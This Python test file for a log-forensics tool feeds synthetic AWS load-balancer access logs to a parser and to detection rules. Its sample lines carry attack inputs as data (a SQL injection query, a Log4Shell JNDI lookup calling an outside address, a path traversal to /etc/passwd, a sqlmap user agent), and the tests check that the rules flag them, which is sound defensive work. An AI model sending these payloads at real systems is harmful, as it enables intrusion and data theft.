"""AWS Elastic Load Balancing access logs through the web access-log parser and rules. Lines here are SYNTHETIC (made-up addresses, names and
paths in AWS's documented ALB, Classic and NLB layouts). A real-sample check runs when ARGUS_AWS_ELB_SAMPLE names plaso's
test_data/aws_elb_access.log (downloaded in CI with a pinned sha256, never committed); it is compared with the count and values plaso's own
aws_elb_access parser test asserts."""
import hashlib
import os
import sys
import unittest
from pathlib import Path

sys.path[:0] = [str(Path(__file__).resolve().parents[2] / "packages" / "core")]
from argus_core.engine import webaccess_rules as WR  # noqa: E402
from argus_core.engine.classify import classify_head  # noqa: E402
from argus_core.engine.parsers import webaccess as W  # noqa: E402
from argus_core.engine.results import Result  # noqa: E402


def alb(ip, target, req, status=200, tstatus=200, ua="Mozilla/5.0", t="2026-03-03T10:00:00.123456Z", actions="forward", reason="-", kind="https"):
    tgt = f"{target}:8080" if target else "-"
    return (f'{kind} {t} app/shop-prod/0123456789abcdef {ip}:40000 {tgt} 0.001 0.002 0.000 {status} {tstatus if target else "-"} 120 3000 "{req}" "{ua}" '
            f'ECDHE-RSA-AES128-GCM-SHA256 TLSv1.2 arn:aws:elasticloadbalancing:eu-west-1:000000000000:targetgroup/shop/abc "Root=1-0-0" "shop.example.com" '
            f'"arn:aws:acm:eu-west-1:000000000000:certificate/x" 1 {t} "{actions}" "-" "{reason}" "{tgt}" "{tstatus if target else "-"}" "-" "-"\n')


def classic(ip, req, status=200, t="2026-03-03T10:00:00.000100Z"):
    return f'{t} legacy-lb {ip}:2817 10.0.0.1:80 0.000073 0.001048 0.000057 {status} {status} 0 29 "{req}" "curl/8.0" - -\n'


NLB = ("tls 2.0 2026-03-03T10:05:00 net/edge/c6e77e28c25b2234 g3d4b5e8bb8464cd 198.51.100.7:51341 172.16.0.5:443 5 2 98 246 - "
       "arn:aws:acm:eu-west-1:000000000000:certificate/x - ECDHE-RSA-AES128-SHA tlsv12 - shop.example.com h2 h2 \"h2\",\"http/1.1\" 2026-03-03T10:04:59\n")

LOG = (alb("10.0.0.8", "172.16.0.10", "GET https://shop.example.com:443/ HTTP/1.1")
       + alb("203.0.113.9", "172.16.0.10", "GET https://shop.example.com:443/item?id=1%27%20UNION%20SELECT%20password%20FROM%20users-- HTTP/1.1", status=500, tstatus=500)
       + alb("203.0.113.9", None, "GET https://shop.example.com:443/?x=${jndi:ldap://203.0.113.9/a} HTTP/1.1", status=403, actions="waf", ua="sqlmap/1.7")
       + alb("10.0.0.9", None, "GET https://shop.example.com:443/slow HTTP/1.1", status=502, reason="TargetConnectionErrorConnectRefused")
       + alb("10.0.0.10", "172.16.0.11", "POST https://shop.example.com:443/api/cart HTTP/2.0", kind="h2")
       + classic("192.0.2.4", "GET http://www.example.com:80/../../etc/passwd HTTP/1.1", status=400)
       + classic("192.0.2.4", "- - - ")
       + NLB)


def run(text):
    a = W.parse(text)
    a["digest"] = WR.digest(a)
    r = Result("ok", "t")
    WR.run_web(r, a, "ev", "0" * 64)
    return a, r


def rules(r):
    return sorted((i.data["rule"], i.data.get("class") or i.data.get("tool")) for i in r.items if i.kind == "finding")


class Parse(unittest.TestCase):
    def test_detect(self):
        self.assertEqual(classify_head(LOG.encode(), len(LOG))["evidence_type"], "web_access_log")
        t = alb("10.0.0.8", "172.16.0.10", "GET https://shop.example.com:443/ HTTP/1.1")
        self.assertNotEqual(classify_head(t.encode()[:200], 4000)["evidence_type"], "web_access_log")      # one cut line is not enough

    def test_fields(self):
        k = W.parse(LOG)
        rq = k["requests"]
        self.assertEqual((k["log_format"], len(rq), k["connections"], k["unmatched_lines"]), ("aws_elb", 6, 2, 0))
        e = rq[0]
        self.assertEqual((e["client"], e["time"], e["method"], e["path"], e["status"], e["bytes"], e["backend"], e["backend_status"], e["lb_name"], e["domain"]),
                         ("10.0.0.8", "2026-03-03T10:00:00Z", "GET", "/", 200, 3000, "172.16.0.10", 200, "app/shop-prod/0123456789abcdef", "shop.example.com"))
        self.assertEqual((rq[1]["path"], rq[1]["query_present"]), ("/item", True))     # scheme, host and query string dropped
        self.assertNotIn("UNION", repr(k))                                         # query strings never leave the parser
        self.assertEqual((rq[2]["backend"], rq[2]["actions"], rq[3]["error_reason"]), (None, "waf", "TargetConnectionErrorConnectRefused"))
        self.assertEqual((rq[4]["request_type"], rq[4]["protocol"]), ("h2", "HTTP/2.0"))
        self.assertEqual((rq[5]["lb_name"], rq[5]["request_type"], rq[5]["path"]), ("legacy-lb", None, "/../../etc/passwd"))

    def test_ipv6_client(self):
        t = alb("[2001:db8::7]", "172.16.0.10", "GET https://shop.example.com:443/ HTTP/1.1")
        self.assertEqual(W.parse(t)["requests"][0]["client"], "2001:db8::7")


class Rules(unittest.TestCase):
    def test_rules_and_elb_summary(self):
        a, r = run(LOG)
        self.assertEqual(rules(r), [("web_attack_pattern", "jndi_lookup"), ("web_attack_pattern", "path_traversal"), ("web_attack_pattern", "sql_injection"),
                                    ("web_scanner_tool", "sqlmap")])
        e = next(i for i in r.items if i.kind == "observation" and i.data.get("artifact") == "aws_elb")
        self.assertEqual((e.data["waf_evaluated"], e.data["waf_blocked"], e.data["lb_5xx_without_target"], e.data["connections"]), (1, 1, 1, 2))
        self.assertEqual(e.data["error_reasons"], {"TargetConnectionErrorConnectRefused": 1})
        self.assertEqual(e.basis[0].locator, "line 3")
        self.assertTrue(r.timeline and all(t.normalized_utc.startswith("2026-03-03T10:00:00") for t in r.timeline))      # UTC by format: on the timeline

    def test_ordinary_is_quiet(self):
        a, r = run(alb("10.0.0.8", "172.16.0.10", "GET https://shop.example.com:443/ HTTP/1.1") + alb("10.0.0.9", "172.16.0.10", "GET https://shop.example.com:443/a.css HTTP/1.1"))
        self.assertEqual(rules(r), [])


class Adversarial(unittest.TestCase):
    def test_noise(self):
        t = LOG + "garbage\n" + alb("1.2.3.4", "5.6.7.8", "GET /" + "a" * 9000 + " HTTP/1.1") + "https 2026-13-45T99:00:00Z x y z\n"
        k = W.parse(t)
        self.assertGreaterEqual(k["unmatched_lines"], 2)
        self.assertEqual(len(k["requests"]), 6)


class Reference(unittest.TestCase):
    def test_plaso_sample(self):
        p = os.environ.get("ARGUS_AWS_ELB_SAMPLE")
        if not p:
            self.skipTest("ARGUS_AWS_ELB_SAMPLE not set")
        data = Path(p).read_bytes()
        self.assertEqual(hashlib.sha256(data).hexdigest(), "2e7a9f24a66e5f9dcb6d13da722115134c10738efd31f7889c38b4c26d6ebad2")
        self.assertEqual(classify_head(data[:2048], len(data))["evidence_type"], "web_access_log")
        k = W.parse(data.decode("utf-8"))
        self.assertEqual((len(k["requests"]) + k["connections"], k["unmatched_lines"]), (16, 0))        # plaso: 16 event_data
        e = k["requests"][0]                                                                          # plaso event 0
        self.assertEqual((e["client"], e["backend"], e["status"], e["backend_status"], e["bytes"], e["method"], e["path"], e["protocol"], e["request_type"],
                          e["lb_name"], e["domain"], e["actions"], e["error_reason"], e["time"]),
                         ("192.168.1.10", "192.168.1.123", 200, 200, 107999, "GET", "/", "HTTP/1.1", "https", "app/production-web/jf29fj2198ejf922",
                          "www.domain.name", "waf,forward", None, "2020-01-11T16:55:20Z"))
        self.assertEqual(e["user_agent"], "Mozilla/5.0 (compatible; MSIE 10.0; Windows NT 6.1; WOW64; Trident/6.0)")
        a, r = run(data.decode("utf-8"))
        self.assertEqual(rules(r), [])


if __name__ == "__main__":
    unittest.main()
